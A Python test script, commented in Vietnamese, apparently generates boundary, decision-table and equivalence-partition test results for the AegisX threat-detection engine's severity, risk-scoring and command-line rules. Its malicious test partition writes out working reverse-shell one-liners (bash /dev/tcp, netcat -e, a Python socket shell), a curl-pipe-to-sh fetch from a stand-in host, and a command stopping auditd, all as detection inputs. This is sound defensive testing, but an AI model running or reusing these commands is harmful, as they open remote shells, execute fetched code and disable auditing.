"""Chạy các hàm THẬT của AegisX để sinh số liệu test case cho báo cáo kiểm thử.

Không chạy mã độc: mọi argv chỉ là chuỗi metadata đưa vào bộ nhận dạng.
Xuất ra JSON (actual/expected/status) để nhúng vào báo cáo.
"""
from __future__ import annotations

import json
from datetime import UTC, datetime
from uuid import uuid4

from aegisx_api.detection.severity import severity_for_score
from aegisx_api.detection.behavior_risk import calculate_behavior_risk
from aegisx_api.detection.engine import DetectionEngine
from aegisx_api.detection.registry import RuleRegistry
from aegisx_api.detection.rules.command_line import command_line_rules
from aegisx_api.models.event import Event


# ---------------------------------------------------------------------------
# 1. BVA — severity_for_score: biên 10/30/60/80 và biên miền 0..100
# ---------------------------------------------------------------------------
def bva_severity():
    # (score, expected). None expected = kỳ vọng ValueError.
    cases = [
        (-1, "ValueError"),
        (0, "informational"),
        (9, "informational"),
        (10, "low"),
        (29, "low"),
        (30, "medium"),
        (59, "medium"),
        (60, "high"),
        (79, "high"),
        (80, "critical"),
        (100, "critical"),
        (101, "ValueError"),
        (True, "ValueError"),   # bool bị từ chối
        (59.9, "ValueError"),   # float bị từ chối
    ]
    rows = []
    for i, (score, expected) in enumerate(cases, 1):
        try:
            actual = severity_for_score(score)  # type: ignore[arg-type]
        except ValueError:
            actual = "ValueError"
        except Exception as exc:  # noqa: BLE001
            actual = f"{type(exc).__name__}"
        rows.append({
            "id": f"TC-SEV-{i:02d}",
            "input": repr(score),
            "expected": expected,
            "actual": actual,
            "status": "PASS" if actual == expected else "FAIL",
        })
    return rows


# ---------------------------------------------------------------------------
# 2. Bảng quyết định — calculate_behavior_risk (max theo chiều + 10 khi >=2 chiều mạnh)
# ---------------------------------------------------------------------------
class _Det:
    def __init__(self, rule_id, score):
        self.rule_id = rule_id
        self.score_contribution = score


def decision_table_risk():
    # Mỗi hàng: mô tả điều kiện + danh sách (rule_id, score) + expected
    cases = [
        ("Rỗng (không detection)", [], 0),
        ("1 chiều mạnh (reverse shell 90)",
         [("BASH_SOCKET_SHELL_V1", 90)], 90),
        ("1 chiều yếu (history 35)",
         [("SHELL_HISTORY_DISABLE_V1", 35)], 35),
        ("2 chiều, mạnh nhất <80 (history35 + firewall60)",
         [("SHELL_HISTORY_DISABLE_V1", 35), ("FIREWALL_DISABLE_V1", 60)], 60),
        ("2 chiều ĐỘC LẬP, mạnh nhất>=80 -> +10 (shell90 + audit85)",
         [("BASH_SOCKET_SHELL_V1", 90), ("AUDIT_DISABLE_V1", 85)], 100),
        ("2 detection CÙNG chiều network_shell -> KHÔNG +10 (90 + 95)",
         [("BASH_SOCKET_SHELL_V1", 90), ("PYTHON_SOCKET_SHELL_V1", 95)], 95),
        ("2 chiều độc lập, mạnh nhất>=80, +10 chạm trần 100 (shell95 + persistence85)",
         [("PYTHON_SOCKET_SHELL_V1", 95), ("SSH_AUTHORIZED_KEYS_WRITE_V1", 85)], 100),
        ("rule không map chiều -> bỏ qua",
         [("RULE_KHONG_TON_TAI", 95)], 0),
        ("score <=0 -> bỏ qua",
         [("BASH_SOCKET_SHELL_V1", 0)], 0),
        ("2 chiều, mạnh nhất=80 vừa đủ ngưỡng +10 (setuid80 + firewall60)",
         [("SETUID_SHELL_V1", 80), ("FIREWALL_DISABLE_V1", 60)], 90),
        ("2 detection CÙNG chiều defense_evasion, mạnh nhất 80 -> KHÔNG +10 (tamper80 + firewall60)",
         [("SECURITY_TOOL_TAMPER_V1", 80), ("FIREWALL_DISABLE_V1", 60)], 80),
    ]
    rows = []
    for i, (desc, dets, expected) in enumerate(cases, 1):
        actual = calculate_behavior_risk([_Det(r, s) for r, s in dets])
        rows.append({
            "id": f"TC-RISK-{i:02d}",
            "desc": desc,
            "expected": expected,
            "actual": actual,
            "status": "PASS" if actual == expected else "FAIL",
        })
    return rows


# ---------------------------------------------------------------------------
# 3. Phân vùng tương đương — bộ nhận dạng argv (benign vs malicious)
# ---------------------------------------------------------------------------
def _event(argv, executable=None, source="process_snapshot", etype="process.command_line_observed"):
    return Event(
        id=uuid4(),
        device_id=uuid4(),
        schema_version=1,
        timestamp=datetime.now(UTC),
        event_type=etype,
        source=source,
        severity_hint="normal",
        metadata_={},
        data={
            "pid": 731,
            "ppid": 1,
            "name": argv[0].rsplit("/", 1)[-1],
            "executable": executable or f"/usr/bin/{argv[0].rsplit('/',1)[-1]}",
            "user": "fixture",
            "uid": 1000,
            "started_at": "2026-11-14T03:00:00+00:00",
            "command_line": argv,
            "command_line_complete": True,
        },
    )


def equivalence_rules():
    eng = DetectionEngine(RuleRegistry(command_line_rules()))

    def fire(argv, executable=None):
        results = eng.evaluate(_event(argv, executable))
        return sorted({r.rule_id for r in results})

    # (mô tả, argv, executable, partition, expected_rule or None)
    cases = [
        # --- Vùng ĐỘC: reverse shell / tamper ---
        ("Bash reverse shell /dev/tcp",
         ["bash", "-c", "bash -i >& /dev/tcp/127.0.0.1/4444 0>&1"], None,
         "malicious", "BASH_SOCKET_SHELL_V1"),
        ("Netcat -e shell",
         ["nc", "10.0.0.1", "4444", "-e", "/bin/sh"], None,
         "malicious", "NETCAT_EXEC_SHELL_V1"),
        ("Python socket shell",
         ["python3", "-c",
          'import socket,os,subprocess;s=socket.socket();s.connect(("127.0.0.1",4444));'
          "os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);"
          'subprocess.call(["/bin/sh","-i"])'],
         "/usr/bin/python3", "malicious", "PYTHON_SOCKET_SHELL_V1"),
        ("curl | sh (tải rồi chạy)",
         ["bash", "-c", "curl -s http://x.test/a.sh | sh"], None,
         "malicious", "DOWNLOAD_PIPE_SHELL_V1"),
        ("Tắt security agent",
         ["systemctl", "stop", "auditd"], "/usr/bin/systemctl",
         "malicious", "SECURITY_TOOL_TAMPER_V1"),
        # --- Vùng LÀNH: gần giống nhưng không phải ---
        ("Bash in chuỗi tcp (không redirect)",
         ["bash", "-c", "echo '/dev/tcp/127.0.0.1/4444 bash -i 0>&1'"], None,
         "benign", None),
        ("Netcat không có -e",
         ["nc", "10.0.0.1", "4444"], None,
         "benign", None),
        ("Python in chuỗi socket (không dup2+shell)",
         ["python3", "-c", 'print("socket.connect /bin/sh demo")'],
         "/usr/bin/python3", "benign", None),
        ("curl tải xuống file (không pipe shell)",
         ["bash", "-c", "curl -s http://x.test/a.sh -o /tmp/a.sh"], None,
         "benign", None),
        ("systemctl restart dịch vụ app thường",
         ["systemctl", "restart", "nginx"], "/usr/bin/systemctl",
         "benign", None),
        ("git status (lệnh thường)",
         ["git", "status"], "/usr/bin/git", "benign", None),
    ]
    rows = []
    for i, (desc, argv, exe, part, expected) in enumerate(cases, 1):
        fired = fire(argv, exe)
        if part == "malicious":
            ok = expected in fired
            exp = f"khớp {expected}"
            act = ", ".join(fired) if fired else "(không khớp)"
        else:
            ok = len(fired) == 0
            exp = "không luật nào khớp"
            act = ", ".join(fired) if fired else "(không khớp)"
        rows.append({
            "id": f"TC-EP-{i:02d}",
            "desc": desc,
            "partition": part,
            "expected": exp,
            "actual": act,
            "status": "PASS" if ok else "FAIL",
        })
    return rows


def main():
    out = {
        "generated_at": datetime.now(UTC).isoformat(),
        "bva_severity": bva_severity(),
        "decision_table_risk": decision_table_risk(),
        "equivalence_rules": equivalence_rules(),
    }
    for key in ("bva_severity", "decision_table_risk", "equivalence_rules"):
        rows = out[key]
        passed = sum(1 for r in rows if r["status"] == "PASS")
        out[f"{key}_summary"] = {"total": len(rows), "passed": passed,
                                 "failed": len(rows) - passed}
    print(json.dumps(out, ensure_ascii=False, indent=2))


if __name__ == "__main__":
    main()
